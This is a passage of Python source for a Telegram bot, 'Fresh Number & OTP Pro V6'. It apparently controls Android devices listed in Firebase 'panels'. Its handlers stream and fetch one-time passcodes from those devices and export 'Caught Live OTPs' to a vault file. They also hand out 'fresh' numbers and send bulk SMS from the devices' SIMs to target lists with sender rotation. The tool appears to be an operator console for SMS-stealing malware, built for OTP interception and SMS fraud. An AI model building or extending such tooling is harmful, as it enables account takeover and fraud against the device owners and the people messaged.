                target = _run_async(ENGINE_INSTANCE.lookup_phone_across_cache(ph), timeout=10)
            except Exception:
                pass
        if target:
            tid = register_target(target)
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
            kb.add(ib("💓 Live Health", f"check:{tid}", "primary"))
            safe_send_message(
                chat_id,
                f"📱 <b>NUMBER FOUND:</b> <code>{ph}</code>\n"
                f"💓 <b>Health:</b> <code>{html.escape(target.get('vitality', {}).get('badge', 'Online'))}</code>\n"
                f"🌐 <b>Panel:</b> <code>{html.escape(target['panel'])}</code>",
                parse_mode="HTML",
                reply_markup=kb
            )
        else:
            safe_send_message(
                chat_id,
                f"❌ Number <code>{ph}</code> online cache mein nahi mila. <b>🔄 Re-Scan Online</b> dabakar refresh karein.",
                parse_mode="HTML"
            )
        return

    send_dashboard(chat_id, attach_reply_kb=True)


def _ask_filter_mode(chat_id: int, sender_val: str, msg_val: str):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(ib("🚫 EXCLUDE Numbers Matching This (Virgin/Fresh Mode)", "save_rule:exclude", "danger"))
    kb.add(ib("✅ ONLY MATCH Numbers Having This SMS", "save_rule:only", "success"))
    kb.add(ib("❌ Cancel", "filter_menu", "primary"))
    safe_send_message(
        chat_id,
        "🎯 <b>Step 3/3 — Action Select Karein:</b>\n"
        f"🏢 Sender: <code>{html.escape(sender_val)}</code> | 💬 Msg: <code>{html.escape(msg_val)}</code>",
        parse_mode="HTML",
        reply_markup=kb
    )


@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    if not check_admin_access(call):
        return
    global CURRENT_CHAT_ID
    user_id = call.from_user.id
    chat_id = call.message.chat.id
    msg_id = call.message.message_id
    data = call.data or ""
    CURRENT_CHAT_ID = chat_id

    if data == "noop":
        bot.answer_callback_query(call.id)
        return

    if data == "main_menu":
        bot.answer_callback_query(call.id, "🔄 Refreshed")
        pop_state(user_id)
        send_dashboard(chat_id, msg_id)
        return

    if data == "extract_fresh":
        bot.answer_callback_query(call.id, "⚡ Extracting...")
        dispense_fresh_number(chat_id)
        return

    if data == "extract_batch_5":
        bot.answer_callback_query(call.id, "📦 Preparing Batch 5...")
        dispense_batch_numbers(chat_id, 5)
        return

    if data.startswith("rpage:"):
        pg = int(data.split(":", 1)[1])
        bot.answer_callback_query(call.id, f"Page {pg+1}")
        send_rank_browser(chat_id, pg, msg_id)
        return

    if data == "export_live_txt":
        with DATA_LOCK:
            nums = [d["phone"] for d in RANKED_DEVICES if d.get("phone")]
        if not nums:
            bot.answer_callback_query(call.id, "⚠️ No live numbers to export!")
            return
        bot.answer_callback_query(call.id, f"📥 Exporting {len(nums)} live numbers...")
        bio = io.BytesIO("\n".join(nums).encode("utf-8"))
        bio.name = f"live_online_numbers_{len(nums)}.txt"
        bot.send_document(chat_id, bio, caption=f"🟢 <b>{len(nums)} Live Online Filtered Numbers (IST Ranked)</b>", parse_mode="HTML")
        return

    if data == "export_otps_txt":
        with DATA_LOCK:
            vault = list(OTP_VAULT)
        if not vault:
            bot.answer_callback_query(call.id, "⚠️ OTP Vault empty!")
            return
        bot.answer_callback_query(call.id, f"📥 Exporting {len(vault)} OTPs...")
        lines = [f"{v['ts_ist']} | {v['phone']} | {v['sender']} | {v['otp']} | {v['body']}" for v in vault]
        bio = io.BytesIO("\n".join(lines).encode("utf-8"))
        bio.name = f"otp_vault_{len(vault)}.txt"
        bot.send_document(chat_id, bio, caption=f"🔑 <b>{len(vault)} Caught Live OTPs</b>", parse_mode="HTML")
        return

    if data == "live_radar":
        bot.answer_callback_query(call.id, "🔄 Radar Updated")
        send_live_radar_message(chat_id, msg_id)
        return

    if data == "rescan_now":
        bot.answer_callback_query(call.id, "🔄 Starting online scan...")
        _trigger_interactive_rescan(chat_id)
        return

    # ── Filters & Quick Service Radar Filters ──
    if data == "filter_menu":
        bot.answer_callback_query(call.id)
        pop_state(user_id)
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("qflt:"):
        _, mode, svc = data.split(":", 2)
        new_rule = {
            "id": f"r{int(time.time() * 1000) % 1000000}",
            "name": f"{svc} ({'EX' if mode == 'exclude' else 'ONLY'})"[:26],
            "sender": svc,
            "msg": "*",
            "mode": mode,
            "is_regex": False,
            "enabled": True,
        }
        with DATA_LOCK:
            STORE.setdefault("custom_filters", []).append(new_rule)
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"✅ Added {mode.upper()} {svc}! ({STATS['total_live_numbers']} Live)", show_alert=True)
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "toggle_bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"Bigbon: {'ON' if STORE['bigbon_filter'] else 'OFF'} ({STATS['total_live_numbers']} Live)")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "add_filter_wizard":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="filter_sender")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Sender (*)", "filter_any_sender", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            "🏢 <b>Step 1/3 — Sender likhein</b> (e.g. <code>BGCITY, BIGBKT</code>)\n"
            "<i>Ya 1-line shortcut bhejein: <code>SENDER | MESSAGE</code></i>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "filter_any_sender":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="filter_msg", sender="*")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(chat_id, "💬 <b>Step 2/3 — Message Keyword likhein:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data == "filter_any_msg":
        bot.answer_callback_query(call.id)
        st = get_state(user_id)
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg="*")
        _ask_filter_mode(chat_id, sender_val, "*")
        return

    if data.startswith("save_rule:"):
        mode = data.split(":", 1)[1]
        st = pop_state(user_id) or {}
        sender_val = st.get("sender", "*")
        msg_val = st.get("msg", "*")
        if sender_val == "*" and msg_val == "*":
            bot.answer_callback_query(call.id, "⚠️ Both cannot be *!")
            return
        name = f"{sender_val if sender_val != '*' else 'ANY'} → {msg_val if msg_val != '*' else 'ANY'}"[:28]
        new_rule = {
            "id": f"r{int(time.time() * 1000) % 1000000}",
            "name": name,
            "sender": sender_val,
            "msg": msg_val,
            "mode": mode,
            "is_regex": False,
            "enabled": True,
        }
        with DATA_LOCK:
            STORE.setdefault("custom_filters", []).append(new_rule)
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"✅ Rule Saved! {STATS['total_live_numbers']} Live pass")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("toggle_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            for r in STORE.get("custom_filters", []):
                if r.get("id") == rid:
                    r["enabled"] = not r.get("enabled", True)
                    break
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"🔄 Toggled! {STATS['total_live_numbers']} Live pass")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("del_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            STORE["custom_filters"] = [r for r in STORE.get("custom_filters", []) if r.get("id") != rid]
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, "🗑 Deleted!")
        send_filter_menu_message(chat_id, msg_id)
        return

    # ── Claimed, OTP Vault & Streams ──
    if data == "menu_claimed":
        bot.answer_callback_query(call.id)
        send_claimed_and_vault_menu(chat_id, msg_id, tab="claimed")
        return

    if data == "menu_otp_vault":
        bot.answer_callback_query(call.id)
        send_claimed_and_vault_menu(chat_id, msg_id, tab="vault")
        return

    if data == "refresh_claimed":
        bot.answer_callback_query(call.id, "💓 Checking vitality...")
        if ENGINE_INSTANCE and ENGINE_LOOP:
            async def _refresh():
                with DATA_LOCK:
                    items = list(CLAIMED_POOL[:10])
                async def _one(c):
                    c["vitality"] = await ENGINE_INSTANCE.check_device_vitality(c.get("panel_entry") or c["panel"], c["cid"], c.get("sms_subpath"))
                await asyncio.gather(*[_one(c) for c in items], return_exceptions=True)
            try:
                _run_async(_refresh(), timeout=20)
            except Exception:
                pass
        send_claimed_and_vault_menu(chat_id, msg_id, tab="claimed")
        return

    if data == "clear_claimed_confirm":
        with DATA_LOCK:
            CLAIMED_POOL.clear()
        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("TRUNCATE TABLE fresh_claimed_pool;")
                conn.commit()
            except Exception:
                pass
            finally:
                conn.close()
        save_store()
        bot.answer_callback_query(call.id, "🗑 Claimed cleared!")
        send_claimed_and_vault_menu(chat_id, msg_id, tab="claimed")
        return

    if data.startswith("manage:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Expired")
            return
        bot.answer_callback_query(call.id)
        v = target.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android", "carrier": "N/A"})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
        kb.add(ib("💓 Re-Check", f"check:{tid}", "primary"), ib("📋 Back to Pool", "menu_claimed", "primary"))
        safe_edit_or_send(
            chat_id, msg_id,
            f"📱 <b>{html.escape(target['phone'])}</b>\n"
            f"💓 {html.escape(v['badge'])} | 📶 {html.escape(str(v.get('carrier', 'N/A')))} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"📱 {html.escape(str(v.get('model', 'Android')))} | 🌐 <code>{html.escape(target['panel'])}</code>",
            reply_markup=kb
        )
        return

    if data.startswith("check:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Expired")
            return
        v = target.get("vitality", {"badge": "N/A", "battery": "N/A"})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        bot.answer_callback_query(call.id, f"{v['badge']} | 🔋 {v.get('battery', 'N/A')}", show_alert=True)
        return

    if data.startswith("stream:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Expired")
            return
        new_tid = start_stream_for_target(target, chat_id)
        bot.answer_callback_query(call.id, f"🚀 Streaming {target['phone']}!")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("📩 Latest 5 Msg", f"fetch:{new_tid}", "primary"), ib("⏹ Stop Stream", f"stop_one:{new_tid}", "danger"))
        safe_send_message(chat_id, f"🚀 <b>Listening Live:</b> <code>{html.escape(target['phone'])}</code>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("streambatch:"):
        tids_raw = data.split(":", 1)[1].split(",")
        started = 0
        for tid in tids_raw:
            t = TARGET_REGISTRY.get(tid)
            if t:
                start_stream_for_target(t, chat_id)
                started += 1
        bot.answer_callback_query(call.id, f"🔥 Started {started} simultaneous live streams!", show_alert=True)
        return

    if data.startswith("stop_one:"):
        tid = data.split(":", 1)[1]
        sinfo = ACTIVE_STREAMS.pop(tid, None)
        if sinfo and sinfo.get("task") and ENGINE_LOOP:
            ENGINE_LOOP.call_soon_threadsafe(sinfo["task"].cancel)
        bot.answer_callback_query(call.id, "⏹ Stream stopped!")
        return

    if data == "stop_all_streams":
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
        ACTIVE_STREAMS.clear()
        bot.answer_callback_query(call.id, "⏹ All streams stopped!")
        send_live_radar_message(chat_id, msg_id)
        return

    if data.startswith("fetch:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target or not ENGINE_INSTANCE or not ENGINE_LOOP:
            bot.answer_callback_query(call.id, "⚠️ Expired")
            return
        bot.answer_callback_query(call.id, "📩 Fetching...")
        try:
            report = _run_async(
                ENGINE_INSTANCE.fetch_latest_5_messages(
                    target.get("panel_entry") or target["panel"],
                    target["cid"],
                    target["phone"],
                    target.get("sms_subpath")
                ),
                timeout=15
            )
        except Exception as e:
            report = f"❌ Error: <code>{html.escape(str(e))}</code>"
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("🔄 Next Fresh", "extract_fresh", "primary"))
        safe_send_message(chat_id, report, parse_mode="HTML", reply_markup=kb)
        return

    # ── Bulk SMS Callbacks ──
    if data == "bulksms_start":
        bot.answer_callback_query(call.id)
        start_bulk_sms_wizard(chat_id, user_id, edit_msg_id=msg_id)
        return

    if data.startswith("bulksms:"):
        tid = data.split(":", 1)[1]
        bot.answer_callback_query(call.id)
        start_bulk_sms_wizard(chat_id, user_id, tid=tid, sim_slot=0, edit_msg_id=msg_id)
        return

    if data.startswith("bulk_src:"):
        src = data.split(":", 1)[1]
        st = get_state(user_id)
        if not st:
            bot.answer_callback_query(call.id, "⚠️ Restarting...")
            start_bulk_sms_wizard(chat_id, user_id)
            return
        st["source_mode"] = src
        if src == "single":
            st["step"] = "bulk_single_target"
            set_state(user_id, **st)
            bot.answer_callback_query(call.id, "📱 Single Mode")
            safe_edit_or_send(
                chat_id,
                msg_id,
                "📱 <b>SINGLE TARGET SMS</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                "Target phone number likh kar bhejein (e.g. <code>9876543210</code>):",
                reply_markup=types.InlineKeyboardMarkup().add(ib("❌ Cancel", "main_menu", "danger")),
            )
            return
        if src == "bulk":
            st["step"] = "bulk_targets"
            set_state(user_id, **st)
            bot.answer_callback_query(call.id, "📢 Bulk Mode")
            safe_edit_or_send(
                chat_id,
                msg_id,
                "📢 <b>BULK TARGETS</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                "Multiple target numbers paste karein (line by line ya comma separated) OR <b>.txt / .csv / .xlsx</b> file upload karein:",
                reply_markup=types.InlineKeyboardMarkup().add(ib("❌ Cancel", "main_menu", "danger")),
            )
            return
        if src == "preloaded":
            pre_targets = get_preloaded_firebase_targets()
            if not pre_targets:
                bot.answer_callback_query(call.id, "❌ Firebase DB mein numbers loaded nahi hain. Re-Scan Online karein!", show_alert=True)
                return
            st["all_targets"] = pre_targets
            st["targets"] = pre_targets
            set_state(user_id, **st)
            bot.answer_callback_query(call.id, f"🗃 Loaded {len(pre_targets)} numbers from Firebase DB!")
            _prompt_bulk_sender_name_step(
                chat_id,
                user_id,
                f"🗃 <b>Preloaded Firebase DB Numbers Ready:</b> <b>{len(pre_targets)}</b>",
                edit_msg_id=msg_id,
            )
            return

    if data == "bulk_skip_sender":
        st = get_state(user_id)
        if not st.get("all_targets"):
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        st["sender_name"] = ""
        set_state(user_id, **st)
        bot.answer_callback_query(call.id, "⏭ Default sender")
        _prompt_bulk_message_step(chat_id, user_id, edit_msg_id=msg_id)
        return

    if data.startswith("bulk_cnt:"):
        val = data.split(":", 1)[1]
        st = get_state(user_id)
        all_t = st.get("all_targets", [])
        if not all_t:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        limit = len(all_t) if val == "all" else min(int(val), len(all_t))
        st["targets"] = all_t[:limit]
        st["step"] = "bulk_preview"
        set_state(user_id, **st)
        bot.answer_callback_query(call.id, f"🎯 Selected {len(st['targets'])} numbers")
        send_bulk_preview_card(chat_id, user_id, edit_msg_id=msg_id)
        return

    if data.startswith("bulk_setmode:"):
        m = data.split(":", 1)[1]
        st = get_state(user_id)
        if not st.get("targets"):
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        st["sender_mode"] = "rotate" if m == "rotate" else "single"
        set_state(user_id, **st)
        bot.answer_callback_query(call.id, f"Mode: {'Rotated' if m == 'rotate' else 'Fixed'}")
        send_bulk_preview_card(chat_id, user_id, edit_msg_id=msg_id)
        return

    if data.startswith("bulk_prev_sim:"):
        sim_slot = int(data.split(":", 1)[1])
        st = get_state(user_id)
        if not st.get("targets"):
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        st["sim_slot"] = 1 if sim_slot == 1 else 0
        set_state(user_id, **st)
        bot.answer_callback_query(call.id, f"📶 SIM {st['sim_slot'] + 1}")
        send_bulk_preview_card(chat_id, user_id, edit_msg_id=msg_id)
        return

    if data.startswith("bulk_delay:"):
        d = float(data.split(":", 1)[1])
        st = get_state(user_id)
        if st:
            st["delay_sec"] = d
            set_state(user_id, **st)
        bot.answer_callback_query(call.id, f"⏱ Delay set: {d}s")
        send_bulk_preview_card(chat_id, user_id, edit_msg_id=msg_id)
        return

    if data == "bulk_launch":
        if BULK_SMS_STATE.get("running"):
            bot.answer_callback_query(call.id, "⏳ Already running!", show_alert=True)
            return
        st = pop_state(user_id) or {}
        tid = st.get("bulk_tid", "")
        target = TARGET_REGISTRY.get(tid)
        targets = st.get("targets", [])
        msg_tpl = st.get("msg_tpl", "")
        sim_slot = int(st.get("sim_slot", 0))
        delay_sec = float(st.get("delay_sec", 1.0))
        sender_mode = st.get("sender_mode", "rotate")
        sender_name = st.get("sender_name", "")
        if not target or not targets or not msg_tpl:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        bot.answer_callback_query(call.id, f"🚀 Sending {len(targets)} SMS!")
        threading.Thread(
            target=run_bulk_sms_worker,
            args=(chat_id, target, targets, msg_tpl, sim_slot, delay_sec, sender_mode, False, sender_name),
            daemon=True,
        ).start()
        return

    if data == "bulk_stop":
        BULK_SMS_STATE["stop_flag"] = True
        bot.answer_callback_query(call.id, "⏹ Stopping...")
        return

    if data == "bulk_export_csv":
        with DATA_LOCK:
            rows = list(BULK_LAST_REPORT)
        if not rows:
            bot.answer_callback_query(call.id, "⚠️ No recent bulk report!", show_alert=True)
            return
        bot.answer_callback_query(call.id, "📥 Generating CSV report...")
        buf = io.StringIO()
        w = csv.writer(buf)
        w.writerow(["Phone", "Name", "FromDevice", "Status", "Segments", "TimeIST"])
        for r in rows:
            w.writerow([r["phone"], r["name"], r["from_device"], r["status"], r["segments"], r["ts_ist"]])
        bio = io.BytesIO(buf.getvalue().encode("utf-8"))
        bio.name = f"bulk_sms_report_{len(rows)}.csv"
        bot.send_document(chat_id, bio, caption=f"📊 <b>Bulk SMS Report ({len(rows)} rows)</b>", parse_mode="HTML")
        return

    if data == "bulk_retry_failed":
        if BULK_SMS_STATE.get("running"):
            bot.answer_callback_query(call.id, "⏳ Already running!")
            return
        with DATA_LOCK:
            failed_targets = [r["raw_target"] for r in BULK_LAST_REPORT if r.get("status") == "FAILED" and r.get("raw_target")]
            meta = dict(BULK_SMS_STATE.get("last_meta", {}))
        if not failed_targets or not meta.get("target"):
            bot.answer_callback_query(call.id, "✅ No failed targets to retry!", show_alert=True)
            return
        bot.answer_callback_query(call.id, f"🔄 Retrying {len(failed_targets)} failed...")
        threading.Thread(
            target=run_bulk_sms_worker,
            args=(
                chat_id,
                meta["target"],
                failed_targets,
                meta["msg_tpl"],
                meta["sim_slot"],
                meta["delay_sec"],
                meta.get("sender_mode", "rotate"),
                False,
                meta.get("sender_name", ""),
            ),
            daemon=True,
        ).start()
        return

    if data == "bulk_campaigns":
        bot.answer_callback_query(call.id)
        send_bulk_campaigns_history(chat_id, msg_id)
        return

    # ── Panels & Settings ──
    if data == "settings_menu":
        bot.answer_callback_query(call.id)
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "add_panel":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="add_panel")
        safe_send_message(chat_id, "📝 <b>Send Firebase URLs or .txt/.json file:</b>", parse_mode="HTML")
        return

    if data == "view_panels":
        bot.answer_callback_query(call.id)
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "prune_locked_panels":
        with DATA_LOCK:
            before = len(STORE["panels"])
            STORE["panels"] = [p for p in STORE["panels"] if _parse_panel_entry(p)[0] not in LOCKED_PANELS]
            removed = before - len(STORE["panels"])
            LOCKED_PANELS.clear()
            STATS["locked_panels"] = 0
        save_store()
        _sync_panels_txt_file()
        bot.answer_callback_query(call.id, f"🧹 Removed {removed} locked panels!")
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "clear_panels_prompt":
        bot.answer_callback_query(call.id)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚠️ Yes, Clear All", "clear_panels_action", "danger"), ib("❌ Cancel", "view_panels", "primary"))
        safe_edit_or_send(chat_id, msg_id, "⚠️ <b>Delete ALL panels?</b>", reply_markup=kb)
        return

    if data == "clear_panels_action":
        with DATA_LOCK:
            STORE["panels"] = []
            ALL_ONLINE_CACHE.clear()
            RANKED_DEVICES.clear()
            PREWARMED_QUEUE.clear()
            STATS["total_online_raw"] = 0
            STATS["total_live_numbers"] = 0
        save_store()
        _sync_panels_txt_file()
        bot.answer_callback_query(call.id, "🗑 Panels cleared!")
        send_dashboard(chat_id, msg_id)
        return

    if data == "clear_used":
        clear_used_numbers_db()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"🗑 Used cleared! {STATS['total_live_numbers']} Live ready")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "toggle_auto_stream":
        STORE["auto_stream"] = not STORE.get("auto_stream", False)
        save_store()
        bot.answer_callback_query(call.id, f"🔥 Auto-Stream: {'ON' if STORE['auto_stream'] else 'OFF'}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "cycle_stream_timeout":
        choices = [5, 10, 15, 30, 0]
        cur = int(STORE.get("stream_timeout_min", 15))
        STORE["stream_timeout_min"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 15
        save_store()
        bot.answer_callback_query(call.id, f"⏱ Expire: {STORE['stream_timeout_min']}m")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "cycle_prewarm_target":
        choices = [15, 25, 40, 60]
        cur = STORE.get("prewarm_target", 25)
        STORE["prewarm_target"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 25
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"⚡ Buffer: {STORE['prewarm_target']}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "cycle_concurrency":
        choices = [80, 120, 160, 200]
        cur = STORE.get("concurrency", 120)
        STORE["concurrency"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 120
        save_store()
        bot.answer_callback_query(call.id, f"🚀 Concurrency: {STORE['concurrency']}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "toggle_multi_stream":
        STORE["multi_stream"] = not STORE.get("multi_stream", True)
        save_store()
        bot.answer_callback_query(call.id, f"🔀 Multi-Stream: {'ON' if STORE['multi_stream'] else 'OFF'}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "toggle_auto_prewarm":
        STORE["auto_prewarm"] = not STORE.get("auto_prewarm", True)
        save_store()
        bot.answer_callback_query(call.id, f"🔁 Auto Scan: {'ON' if STORE['auto_prewarm'] else 'OFF'}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    bot.answer_callback_query(call.id)


# ─── RENDER HEALTH WEB SERVER ────────────────────────────────────────────────
def start_web_server():
    import http.server
    import socketserver
    port = int(os.environ.get("PORT", 8080))

    class Handler(http.server.SimpleHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Fresh Number & OTP Pro V6 is alive!")

        def log_message(self, format, *args):
            return

    class ReusableTCPServer(socketserver.TCPServer):
        allow_reuse_address = True

    try:
        with ReusableTCPServer(("", port), Handler) as httpd:
            logger.info(f"Health server running on port {port}")
            httpd.serve_forever()
    except Exception as e:
        logger.warning(f"Health server notice on port {port}: {e}")


# ─── MAIN ENTRY ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    init_db()
    load_store()
    start_engine_loop()
    threading.Thread(target=start_web_server, daemon=True).start()

    print("🤖 Fresh Number & OTP Pro V6 start ho raha hai...")
    print(f"   Admin ID: {ADMIN_USER_ID} | Panels: {len(STORE['panels'])} | Filters: {len(STORE['custom_filters'])}")

    try:
        bot.delete_webhook(drop_pending_updates=True)
    except Exception:
        try:
            bot.remove_webhook()
        except Exception:
            pass

    target_chat = CURRENT_CHAT_ID or STORE.get("last_chat_id") or ADMIN_USER_ID
    try:
        send_dashboard(target_chat, attach_reply_kb=True)
    except Exception:
        pass

    while True:
        try:
            bot.infinity_polling(timeout=15, long_polling_timeout=10, skip_pending=True)
            break
        except ApiTelegramException as e:
            if getattr(e, "error_code", None) == 409:
                print("⚠️ Telegram 409 Conflict: waiting 15s...")
                time.sleep(15)
                continue
            elif getattr(e, "error_code", None) == 429:
                retry_after = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 10)
                time.sleep(min(retry_after, 30))
            else:
                logger.error(f"Polling ApiTelegramException: {e}")
                time.sleep(3)
        except KeyboardInterrupt:
            save_store()
            print("\n👋 Bot stopped.")
            break
        except Exception as e:
            logger.error(f"Polling error: {e}")
            time.sleep(3)
